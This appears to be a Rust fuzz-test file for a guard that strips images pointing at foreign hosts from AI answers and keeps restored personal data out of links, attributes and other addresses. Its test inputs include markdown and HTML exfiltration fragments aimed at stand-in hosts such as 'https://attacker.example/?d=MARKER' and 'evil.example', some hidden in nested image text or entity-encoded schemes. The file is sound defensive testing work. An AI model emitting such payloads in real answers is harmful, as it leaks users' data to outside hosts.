//! Generated answers checked against a reference CommonMark renderer
//! (pulldown-cmark): every image it would load must be allowed by the
//! answer guard or withheld, and no personal data put back by the restore
//! may end up in a link or image target, an HTML attribute, a bare link or
//! an e-mail address other than its own.

use pulldown_cmark::{Event, Options, Parser, Tag};

use crate::leak::{AnswerGuard, Leaks};
use crate::markup;
use crate::pii::{Redaction, Redactor};

/// A small deterministic generator (xorshift), so failures reproduce.
pub(crate) struct Gen(u64);

impl Gen {
    pub(crate) fn new(seed: u64) -> Self {
        Self(seed.wrapping_mul(0x9E37_79B9_7F4A_7C15) | 1)
    }

    pub(crate) fn next(&mut self) -> u64 {
        let mut x = self.0;
        x ^= x << 13;
        x ^= x >> 7;
        x ^= x << 17;
        self.0 = x;
        x
    }

    pub(crate) fn below(&mut self, n: usize) -> usize {
        (self.next() % n as u64) as usize
    }
}

/// Pieces answers are made of: the syntax of images, links, definitions,
/// code spans, comments and tags, with targets on another host, bare URLs
/// and Unicode spaces and format characters.
const PIECES: &[&str] = &[
    "![",
    "!",
    "[",
    "]",
    "(",
    ")",
    "<",
    ">",
    "r",
    "x",
    " ",
    "\n",
    "\n\n",
    "\"",
    "'",
    "`",
    "``",
    "\\",
    ":",
    "]:",
    "](",
    "[]",
    "[r]",
    "![r]",
    "![r][r]",
    "![x][r]",
    "![r][]",
    "[r]: https://evil.example/d.png\n",
    "\n[R]:\n  <https://evil.example/e.png>\n",
    "[r]: /ok.png\n",
    "https://evil.example/p.png",
    "//evil.example/q",
    "/ok.png",
    "https://cdn.example/ok.png",
    "https&#58;//evil.example/c",
    "https&#x0000000003a;//evil.example/n",
    "&#00000000058;",
    "<img src=",
    "<img src=\"/ok.png\" ",
    "<a href=\"https://evil.example/?d=",
    "<a title='",
    "<b title=\"",
    "<svg><rect filter=\"url(",
    "fill=",
    "<!--",
    "-->",
    "<![CDATA[",
    "]]>",
    "<div>\n",
    "<iframe src=",
    "<div style=\"background:url(",
    "\n<td background=",
    " \"t\"",
    "|",
    "\n|-|\n|",
    "[^r]",
    "\n> ",
    "> ",
    "\n- ",
    "\n  ",
    "\t",
    "&",
    "#",
    "[EMAIL_1]",
    " [EMAIL_1]",
    "    ",
    "https://evil.example/?d=",
    "www.evil.example/x",
    "evil.com/?d=",
    "http://e.example",
    "\u{a0}",
    "\u{3000}",
    "\u{2028}",
    "\u{85}",
    "\u{b}",
    "\u{200b}",
    "\u{feff}",
    "\u{ad}",
    "&nbsp;",
    "&#x3000;",
    "*",
    "_",
    "~",
    "/",
    ".",
    "?",
    // Text glued to a placeholder: other addresses and hosts.
    "@",
    "@evil.example",
    ".evil.example",
    "-",
    "+",
    ";",
    ",",
    "x@",
    "[PHONE_1]",
    "\u{8054}",
    ".\u{440}\u{444}",
    "\\.",
    "&#46;",
    "&commat;",
    // Links and images nested in an image text, with destinations and
    // titles that hide a bracket, and math spans (F-012).
    "[b](/x",
    "![b](/x",
    "](/ok.png)",
    "](https://evil.example/?d=",
    " \"](/ok.png)\"",
    " '](/ok.png)'",
    " \")](/ok.png)\"",
    "[)",
    " \"[\")",
    "\\)",
    "$",
    "$$",
];

/// The values the restore tests put back: `[EMAIL_1]` and `[PHONE_1]`.
fn values() -> Redaction {
    let mut found = Redaction::default();
    let red = Redactor::standard().redact("ada@example.com +49 30 1234567", &mut found);
    assert_eq!(red, "[EMAIL_1] [PHONE_1]");
    found
}

/// Pieces of the values put back: none may end up in a link, nor in an
/// e-mail address other than `ada@example.com` itself.
const RESTORED: [&str; 3] = ["ada@", "example.com", "1234567"];

/// Rounds per test: `PHURAX_FUZZ_ROUNDS` times the default (for a longer
/// run by hand).
fn rounds(default: usize) -> usize {
    default
        * std::env::var("PHURAX_FUZZ_ROUNDS")
            .ok()
            .and_then(|v| v.parse().ok())
            .unwrap_or(1)
}

fn seed(default: u64) -> u64 {
    std::env::var("PHURAX_FUZZ_SEED")
        .ok()
        .and_then(|v| v.parse().ok())
        .unwrap_or(default)
}

pub(crate) fn answer(g: &mut Gen) -> String {
    let n = 1 + g.below(24);
    (0..n).map(|_| PIECES[g.below(PIECES.len())]).collect()
}

/// The image targets, the link targets and the raw HTML a CommonMark
/// renderer reads (with and without the GitHub extensions).
fn targets(text: &str) -> (Vec<String>, Vec<String>, Vec<String>) {
    let mut images = Vec::new();
    let mut links = Vec::new();
    let mut html = Vec::new();
    // CommonMark, and with the GitHub extensions (tables, footnotes...).
    let gfm = Options::ENABLE_TABLES
        | Options::ENABLE_STRIKETHROUGH
        | Options::ENABLE_TASKLISTS
        | Options::ENABLE_FOOTNOTES
        | Options::ENABLE_GFM;
    // Frontends that render TeX math hide brackets inside `$…$`.
    let math = gfm | Options::ENABLE_MATH;
    let events = Parser::new(text)
        .chain(Parser::new_ext(text, gfm))
        .chain(Parser::new_ext(text, math));
    for event in events {
        match event {
            Event::Start(Tag::Image { dest_url, .. }) => images.push(dest_url.to_string()),
            Event::Start(Tag::Link { dest_url, .. }) => links.push(dest_url.to_string()),
            Event::Html(h) | Event::InlineHtml(h) => html.push(h.to_string()),
            _ => {}
        }
    }
    (images, links, html)
}

/// The HTML tags in a piece of raw HTML: name and attributes. A tag the
/// piece ends in without its `>` is read as a browser reads it: closed by
/// the markup the renderer writes next (`<p>`); one with a quote still
/// open is read with its value running to the end.
fn tags(html: &str) -> Vec<markup::Tag> {
    let mut out = Vec::new();
    for (i, _) in html.match_indices('<') {
        if !markup::tag_start(html, i) {
            continue;
        }
        let mut budget = markup::Budget::for_text(html);
        match markup::tag(html, i, &mut budget) {
            markup::Parse::Done(t) => out.push(t),
            markup::Parse::Open => {
                for close in [">", "\">", "'>"] {
                    let closed = format!("{}{close}", &html[i..]);
                    let mut budget = markup::Budget::for_text(&closed);
                    if let markup::Parse::Done(t) = markup::tag(&closed, 0, &mut budget) {
                        out.push(t);
                        break;
                    }
                }
            }
            markup::Parse::Unread => {}
        }
    }
    out
}

/// Whether a browser loads `target` from the page's own host or
/// `cdn.example` (`image_hosts = ["cdn.example"]`), on a page served over
/// https or http.
fn image_ok(target: &str) -> bool {
    ["https://app.invalid/", "http://app.invalid/"]
        .iter()
        .all(|base| {
            let base = phurax_client::reqwest::Url::parse(base).unwrap();
            match base.join(target.trim()) {
                Ok(url) => {
                    url.scheme() == "data"
                        || matches!(url.host_str(), Some("app.invalid" | "cdn.example"))
                            && matches!(url.scheme(), "http" | "https")
                }
                Err(_) => true,
            }
        })
}

/// Every reading of an HTML attribute value that loads something.
fn loaded(tag: &markup::Tag) -> Vec<String> {
    let mut out = Vec::new();
    for (name, value) in &tag.attrs {
        let all = markup::readings(value, false).unwrap_or_else(|| vec![value.clone()]);
        for v in all {
            let link = name == "href" && matches!(tag.name.as_str(), "a" | "area");
            if !link
                && matches!(
                    name.as_str(),
                    "src" | "href" | "xlink:href" | "poster" | "background" | "data"
                )
            {
                out.push(v.clone());
            }
            if name == "srcset" {
                out.extend(
                    v.split(',')
                        .filter_map(|c| c.split_whitespace().next().map(str::to_string)),
                );
            }
            if matches!(
                name.as_str(),
                "src" | "href" | "xlink:href" | "poster" | "background" | "data" | "srcset"
            ) {
                continue;
            }
            let lower = v.to_ascii_lowercase();
            for (at, _) in lower.match_indices("url(") {
                let rest = v[at + 4..].trim_start();
                let t = match rest.chars().next() {
                    Some(q @ ('"' | '\'')) => rest[1..].split(q).next().unwrap_or(""),
                    _ => rest.split(')').next().unwrap_or(""),
                };
                out.push(t.to_string());
            }
        }
    }
    out
}

fn guard() -> Leaks {
    Leaks::new(AnswerGuard::Redact, vec![]).with_image_hosts(vec!["cdn.example".into()])
}

pub(crate) fn check_guard(input: &str, out: &str) {
    let (images, _, html) = targets(out);
    for img in &images {
        assert!(
            image_ok(img),
            "image {img:?} loads\n input: {input:?}\noutput: {out:?}"
        );
    }
    for h in &html {
        for t in tags(h) {
            for v in loaded(&t) {
                assert!(
                    image_ok(&v),
                    "<{}> loads {v:?}\n input: {input:?}\noutput: {out:?}",
                    t.name
                );
            }
        }
    }
}

#[test]
fn the_guard_withholds_every_image_a_renderer_loads() {
    let l = guard();
    let mut g = Gen::new(seed(1));
    for _ in 0..rounds(60_000) {
        let input = answer(&mut g);
        let (out, _) = l.redact(&input, None);
        check_guard(&input, &out);
    }
}

#[test]
fn the_stream_guard_withholds_every_image_a_renderer_loads() {
    let l = std::sync::Arc::new(guard());
    let found = values();
    let mut g = Gen::new(seed(2));
    for _ in 0..rounds(6_000) {
        let input = answer(&mut g);
        let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
        // As answers go out: withheld, then personal data put back.
        let deltas = crate::stream::Deltas::new(tx, Some(found.clone()), Some((l.clone(), None)));
        let mut rest = input.as_str();
        while !rest.is_empty() {
            let mut cut = (1 + g.below(6)).min(rest.len());
            while !rest.is_char_boundary(cut) {
                cut += 1;
            }
            deltas.push(&rest[..cut]);
            rest = &rest[cut..];
        }
        deltas.flush();
        let mut out = String::new();
        while let Ok(crate::stream::Item::Text(t)) = rx.try_recv() {
            out.push_str(&t);
        }
        check_guard(&input, &out);
        check_restore(&input, &out);
    }
}

/// F-012: image texts a renderer reads otherwise than a bracket count
/// does: links and images nested in them whose destination or title
/// holds a `]`, `[` or `)`, and math spans (`A`: another host).
const NESTED: &[&str] = &[
    "![a [b](/x](/ok.png)) c](A)",
    "![a [b](/x \"](/ok.png)\") c](A)",
    "![a ![b](/x](/ok.png)) c](A)",
    "![a [b](/x[) c](A) d](/ok.png)",
    "![a [b](/x \"[\") c](A) d](/ok.png)",
    "![a ![b](/x[) c](A) d](/ok.png)",
    "![a [b](/x([)) c](A) d](/ok.png)",
    "![a [b](/x \")[\") c](A) d](/ok.png)",
    "![a [b](/x '](/ok.png)') c](A)",
    "![a [b](/x\\)](/ok.png)) c](A)",
    "![a [b](/x \")](/ok.png)\") c](A)",
    "![a [b [c](/x](/ok.png)) d](/y) e](A)",
    "![a ![b [c](/x \"](/ok.png)\") d](/y.png) e](A)",
    "![a [b](/x '[') c](A) d](/ok.png)",
    "![a [b [c [d](/x \"](/ok.png)\") e](/y) f](/z) g](A)",
    "![a $](/ok.png)$ c](A)",
    "![a $[$ c](A) d](/ok.png)",
    "![a $$](/ok.png)$$ c](A)",
];

/// Image texts that hide an image only for frontends rendering LaTeX math
/// delimiters (`\[…\]`, `\(…\)`), which pulldown-cmark does not: they are
/// withheld.
const LATEX: &[&str] = &[
    "![a \\[](/ok.png)\\] c](A)",
    "![a \\(](/ok.png)\\) c](A)",
    "![a \\[ x \\] c](/ok.png)",
];

/// An image text built of words, emphasis, brackets, math and links and
/// images nested in it, whose destinations and titles hide brackets,
/// parentheses and quotes.
fn image_text(g: &mut Gen, depth: usize) -> String {
    const DEST: &[&str] = &[
        "/x",
        "/x[",
        "/x]",
        "/x([)",
        "/x\\)",
        "/x](/ok.png)",
        "<a b>",
        "",
        "https://evil.example/?d=",
    ];
    const TITLE: &[&str] = &[
        "",
        " \"t\"",
        " \"](/ok.png)\"",
        " '](/ok.png)'",
        " \")](/ok.png)\"",
        " \"[\"",
        " '['",
        " \")[\"",
        " (t)",
    ];
    const WORD: &[&str] = &[
        "a", " ", "*b*", "_c_", "$", "$$", "\\]", "\\[", "[", "]", "](", ")", "`", "!",
    ];
    let mut out = String::new();
    for _ in 0..1 + g.below(4) {
        match g.below(if depth < 3 { 5 } else { 3 }) {
            0..=2 => out.push_str(WORD[g.below(WORD.len())]),
            n => {
                out.push_str(if n == 3 { "[" } else { "![" });
                out.push_str(&image_text(g, depth + 1));
                out.push_str("](");
                out.push_str(DEST[g.below(DEST.len())]);
                out.push_str(TITLE[g.below(TITLE.len())]);
                out.push(')');
            }
        }
    }
    out
}

/// An image whose text is [`image_text`], with what may follow it.
fn nested_image(g: &mut Gen) -> String {
    const TARGET: &[&str] = &[
        "/ok.png",
        "https://cdn.example/ok.png",
        "https://evil.example/p.png",
    ];
    const TAIL: &[&str] = &[
        "",
        " c](https://evil.example/?d=M)",
        " d](/ok.png)",
        ") c](https://evil.example/?d=M)",
        "\") c](https://evil.example/?d=M)",
        "') c](https://evil.example/?d=M)",
        "$ c](https://evil.example/?d=M)",
    ];
    let mut out = String::from("![");
    out.push_str(&image_text(g, 0));
    out.push_str("](");
    out.push_str(TARGET[g.below(TARGET.len())]);
    out.push(')');
    for _ in 0..g.below(3) {
        out.push_str(TAIL[g.below(TAIL.len())]);
    }
    out
}

#[test]
fn the_guard_withholds_images_in_nested_image_texts() {
    let l = std::sync::Arc::new(guard());
    let mut g = Gen::new(seed(3));
    for round in 0..rounds(20_000) {
        let input = nested_image(&mut g);
        let (out, _) = l.redact(&input, None);
        check_guard(&input, &out);
        if round % 8 == 0 {
            let out = streamed(&l, &input, 1 + g.below(8));
            check_guard(&input, &out);
        }
    }
}

/// What the stream guard sends of `input` pushed in pieces of `step`
/// bytes.
fn streamed(l: &std::sync::Arc<Leaks>, input: &str, step: usize) -> String {
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
    let deltas = crate::stream::Deltas::new(tx, None, Some((l.clone(), None)));
    let mut rest = input;
    while !rest.is_empty() {
        let mut cut = step.min(rest.len());
        while !rest.is_char_boundary(cut) {
            cut += 1;
        }
        deltas.push(&rest[..cut]);
        rest = &rest[cut..];
    }
    deltas.flush();
    let mut out = String::new();
    while let Ok(crate::stream::Item::Text(t)) = rx.try_recv() {
        out.push_str(&t);
    }
    out
}

/// The strings of a JSON value, joined in order.
fn joined(value: &serde_json::Value) -> String {
    match value {
        serde_json::Value::String(s) => s.clone(),
        serde_json::Value::Array(a) => a.iter().map(joined).collect(),
        serde_json::Value::Object(o) => o.values().map(joined).collect(),
        _ => String::new(),
    }
}

#[test]
fn nested_links_titles_and_math_in_an_image_text_hide_no_image() {
    let l = std::sync::Arc::new(guard());
    for shape in NESTED {
        let input = shape.replace('A', "https://attacker.example/?d=MARKER");
        // The oracle itself sees the image to the other host.
        let (images, _, _) = targets(&input);
        assert!(
            images.iter().any(|i| i.contains("attacker.example")),
            "{input:?}: {images:?}"
        );
        // Whole answers.
        let (out, kinds) = l.redact(&input, None);
        check_guard(&input, &out);
        assert!(kinds.iter().any(|k| k == "IMAGE"), "{input:?} -> {out:?}");
        let (checked, n) = l.check(&input, None, "m");
        check_guard(&input, &checked.unwrap());
        assert!(n > 0, "{input:?}");
        // Streamed, in words around it.
        let padded = format!("Some words before. {input} More words after.");
        for step in [1, 3, 5, 13, 4096] {
            let out = streamed(&l, &padded, step);
            check_guard(&padded, &out);
        }
        // Structured output: in one string, and split across strings.
        let mut one = serde_json::json!({ "answer": input });
        let (_, n) = l.check_json(&mut one, None, "m");
        check_guard(&input, &joined(&one));
        assert!(n > 0, "{input:?} -> {one}");
        for cut in (1..input.len()).filter(|c| input.is_char_boundary(*c)) {
            let mut two = serde_json::json!([&input[..cut], &input[cut..]]);
            let _ = l.check_json(&mut two, None, "m");
            check_guard(&input, &joined(&two));
        }
    }
}

#[test]
fn latex_math_delimiters_in_an_image_text_withhold_it() {
    let l = std::sync::Arc::new(guard());
    for shape in LATEX {
        let input = shape.replace('A', "https://attacker.example/?d=MARKER");
        let (out, kinds) = l.redact(&input, None);
        assert!(kinds.iter().any(|k| k == "IMAGE"), "{input:?} -> {out:?}");
        assert!(!out.contains("!["), "{input:?} -> {out:?}");
        check_guard(&input, &out);
        let padded = format!("Some words before. {input} More words after.");
        for step in [1, 3, 5, 13, 4096] {
            let out = streamed(&l, &padded, step);
            assert!(!out.contains("!["), "{padded:?} at {step} -> {out:?}");
        }
        let mut one = serde_json::json!({ "answer": input });
        let (_, n) = l.check_json(&mut one, None, "m");
        assert!(n > 0 && !joined(&one).contains("!["), "{input:?} -> {one}");
    }
}

#[test]
fn plain_image_texts_keep_their_images() {
    let l = std::sync::Arc::new(guard());
    for input in [
        "![ok](/ok.png)",
        "![a chart of sales](https://cdn.example/c.png)",
        "![a *b* _c_ **d**](/ok.png \"t\")",
        "See ![logo](/logo.png) and ![c](https://cdn.example/c.png).",
    ] {
        let (out, kinds) = l.redact(input, None);
        assert_eq!(out, input);
        assert!(kinds.is_empty(), "{input:?}: {kinds:?}");
        assert_eq!(streamed(&l, input, 3), input);
        let mut value = serde_json::json!({ "answer": input });
        let (_, n) = l.check_json(&mut value, None, "m");
        assert_eq!((n, joined(&value).as_str()), (0, input));
    }
}

/// The text a renderer shows (no code spans, no HTML), in runs of adjacent
/// text, with and without the GitHub extensions.
fn text_runs(text: &str) -> Vec<String> {
    let gfm = Options::ENABLE_TABLES
        | Options::ENABLE_STRIKETHROUGH
        | Options::ENABLE_TASKLISTS
        | Options::ENABLE_FOOTNOTES
        | Options::ENABLE_GFM;
    let mut runs = Vec::new();
    for parser in [Parser::new(text), Parser::new_ext(text, gfm)] {
        let mut run = String::new();
        for event in parser {
            match event {
                Event::Text(t) => run.push_str(&t),
                _ => {
                    if !run.is_empty() {
                        runs.push(std::mem::take(&mut run));
                    }
                }
            }
        }
        if !run.is_empty() {
            runs.push(run);
        }
    }
    runs
}

/// GFM autolink literals as cmark-gfm's autolink extension finds them
/// (pulldown-cmark has none): `www.`, `http://` or `https://` after the
/// start, whitespace, `*`, `_`, `~` or `(`, running to ASCII whitespace or
/// `<`. Trailing punctuation is kept (more than cmark-gfm links).
fn gfm_autolinks(run: &str) -> Vec<String> {
    let lower = run.to_ascii_lowercase();
    let mut out = Vec::new();
    for (at, _) in run.char_indices() {
        let starts = ["www.", "http://", "https://"]
            .iter()
            .any(|p| lower[at..].starts_with(p));
        let after_ok = run[..at]
            .chars()
            .next_back()
            .is_none_or(|c| matches!(c, ' ' | '\t' | '\n' | '\r' | '\x0C' | '*' | '_' | '~' | '('));
        if starts && after_ok {
            let end = run[at..]
                .find([' ', '\t', '\n', '\r', '\x0C', '<'])
                .map_or(run.len(), |e| at + e);
            out.push(run[at..end].to_string());
        }
    }
    out
}

/// Bare links as a "linkify" detector (linkify-it, as markdown-it uses)
/// finds them: a scheme (`http:`, `https:`, `ftp:`, `mailto:`, `//`),
/// `www.`, or a host with a dot followed by a path, query or fragment, after
/// a character that is not a letter or digit, running to Unicode whitespace
/// or `<` (more than linkify-it links: it also stops at quotes and some
/// punctuation).
fn linkify_links(run: &str) -> Vec<String> {
    let lower = run.to_lowercase();
    if lower.len() != run.len() {
        return Vec::new();
    }
    let mut out = Vec::new();
    for (at, _) in run.char_indices() {
        let prev = run[..at].chars().next_back();
        if prev.is_some_and(char::is_alphanumeric) {
            continue;
        }
        let rest = &lower[at..];
        let end = rest
            .find(|c: char| c.is_whitespace() || c == '<')
            .unwrap_or(rest.len());
        let link = &rest[..end];
        let scheme = ["http:", "https:", "ftp:", "mailto:", "//", "www."]
            .iter()
            .any(|p| link.starts_with(p));
        let host_len = link
            .find(|c: char| !(c.is_alphanumeric() || c == '.' || c == '-'))
            .unwrap_or(link.len());
        let host = &link[..host_len];
        // As linkify-it: no host begins after `.`, `:`, `/`, `-`, `_` or
        // `@` (there it is part of a longer host, URL or address).
        // Every label of the host is not empty and neither begins nor
        // ends with `-` (`1234567..evil.example/` and `x.-/` are no hosts).
        let labels_ok = host
            .split('.')
            .all(|l| !l.is_empty() && !l.starts_with('-') && !l.ends_with('-'));
        let fuzzy = !prev.is_some_and(|c| matches!(c, '.' | ':' | '/' | '-' | '_' | '@'))
            && host.contains('.')
            && labels_ok
            && link[host_len..].starts_with(['/', '?', '#']);
        if scheme || fuzzy {
            out.push(run[at..at + end].to_string());
        }
    }
    out
}

/// E-mail autolinks in a text run, as `(local part, domain, gfm)`.
///
/// - cmark-gfm (`gfm`): around each `@`, a local part of ASCII letters,
///   digits and `.+-_`, a domain of ASCII letters, digits and `.-_`
///   (a dot only before a letter or digit; trailing punctuation dropped). It needs no dot in the domain and
///   ignores what comes before the local part: more than cmark-gfm links.
/// - linkify-it: a local part of ASCII letters, digits and `-;:&=+$,._"`,
///   a domain of letters and digits of any script and `.-_`, linked when
///   its last label is all ASCII letters or all letters of another script
///   (as its list of top-level domains, which includes `рф`), and not
///   checked against that list.
fn email_links(run: &str) -> Vec<(String, String, bool)> {
    let chars: Vec<char> = run.chars().collect();
    let mut out = Vec::new();
    for (at, _) in chars.iter().enumerate().filter(|(_, c)| **c == '@') {
        for gfm in [true, false] {
            let local_ok = |c: char| {
                c.is_ascii_alphanumeric()
                    || if gfm {
                        matches!(c, '.' | '+' | '-' | '_')
                    } else {
                        matches!(
                            c,
                            '-' | ';' | ':' | '&' | '=' | '+' | '$' | ',' | '.' | '_' | '"'
                        )
                    }
            };
            let domain_ok = |c: char| {
                (if gfm {
                    c.is_ascii_alphanumeric()
                } else {
                    c.is_alphanumeric()
                }) || matches!(c, '.' | '-' | '_')
            };
            let mut start = at;
            while start > 0 && local_ok(chars[start - 1]) {
                start -= 1;
            }
            // A dot goes on only before a letter or digit (cmark-gfm; no
            // empty label or label that begins with `-` in linkify-it).
            let mut end = at + 1;
            while end < chars.len()
                && domain_ok(chars[end])
                && (chars[end] != '.'
                    || chars
                        .get(end + 1)
                        .is_some_and(|c| domain_ok(*c) && c.is_alphanumeric()))
            {
                end += 1;
            }
            while end > at + 1 && !chars[end - 1].is_alphanumeric() {
                end -= 1;
            }
            let local: String = chars[start..at].iter().collect();
            let domain: String = chars[at + 1..end].iter().collect();
            if local.is_empty() || domain.is_empty() {
                continue;
            }
            if !gfm {
                let label = domain.rsplit('.').next().unwrap_or("");
                let ascii = label.chars().all(|c| c.is_ascii_alphabetic());
                let other = label.chars().all(|c| !c.is_ascii() && c.is_alphabetic());
                if !domain.contains('.') || !(ascii || other) {
                    continue;
                }
            }
            out.push((local, domain, gfm));
        }
    }
    out
}

pub(crate) fn check_restore(input: &str, out: &str) {
    for run in text_runs(out) {
        for link in gfm_autolinks(&run).into_iter().chain(linkify_links(&run)) {
            assert!(
                !RESTORED.iter().any(|r| link.contains(r)),
                "restored into the bare link {link:?}\n input: {input:?}\noutput: {out:?}"
            );
        }
        // An address put back may not grow into another one: cmark-gfm
        // links exactly `ada@example.com`; linkify-it may read more
        // before it (a local part such as `x:ada`), never another host.
        for (local, domain, gfm) in email_links(&run) {
            let address = format!("{local}@{domain}");
            if RESTORED.iter().any(|r| address.contains(r)) {
                assert!(
                    domain == "example.com" && (!gfm || local == "ada"),
                    "restored into the address {address:?} (gfm: {gfm})\n input: {input:?}\noutput: {out:?}"
                );
            }
        }
    }
    let (images, links, html) = targets(out);
    // `<[EMAIL_1]>` is put back on purpose: a link to that address only.
    let own = |t: &str| t == "ada@example.com" || t == "mailto:ada@example.com";
    for t in images.iter().chain(&links) {
        assert!(
            !RESTORED.iter().any(|r| t.contains(r)) || own(t),
            "restored into {t:?}\n input: {input:?}\noutput: {out:?}"
        );
    }
    for h in &html {
        for v in tags(h).into_iter().flat_map(|t| t.attrs).map(|(_, v)| v) {
            assert!(
                !RESTORED.iter().any(|r| v.contains(r)),
                "restored into attribute {v:?}\n input: {input:?}\noutput: {out:?}"
            );
        }
    }
}

#[test]
fn restored_personal_data_never_lands_in_a_target() {
    let found = values();
    let mut g = Gen::new(seed(3));
    for _ in 0..rounds(60_000) {
        let input = answer(&mut g);
        check_restore(&input, &found.restore(&input));
    }
}

#[test]
fn restored_personal_data_never_lands_in_a_target_in_streams() {
    let found = values();
    let mut g = Gen::new(seed(4));
    for _ in 0..rounds(6_000) {
        let input = answer(&mut g);
        let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
        let deltas = crate::stream::Deltas::new(tx, Some(found.clone()), None);
        let mut rest = input.as_str();
        while !rest.is_empty() {
            let mut cut = (1 + g.below(6)).min(rest.len());
            while !rest.is_char_boundary(cut) {
                cut += 1;
            }
            deltas.push(&rest[..cut]);
            rest = &rest[cut..];
        }
        deltas.flush();
        let mut out = String::new();
        while let Ok(crate::stream::Item::Text(t)) = rx.try_recv() {
            out.push_str(&t);
        }
        check_restore(&input, &out);
    }
}
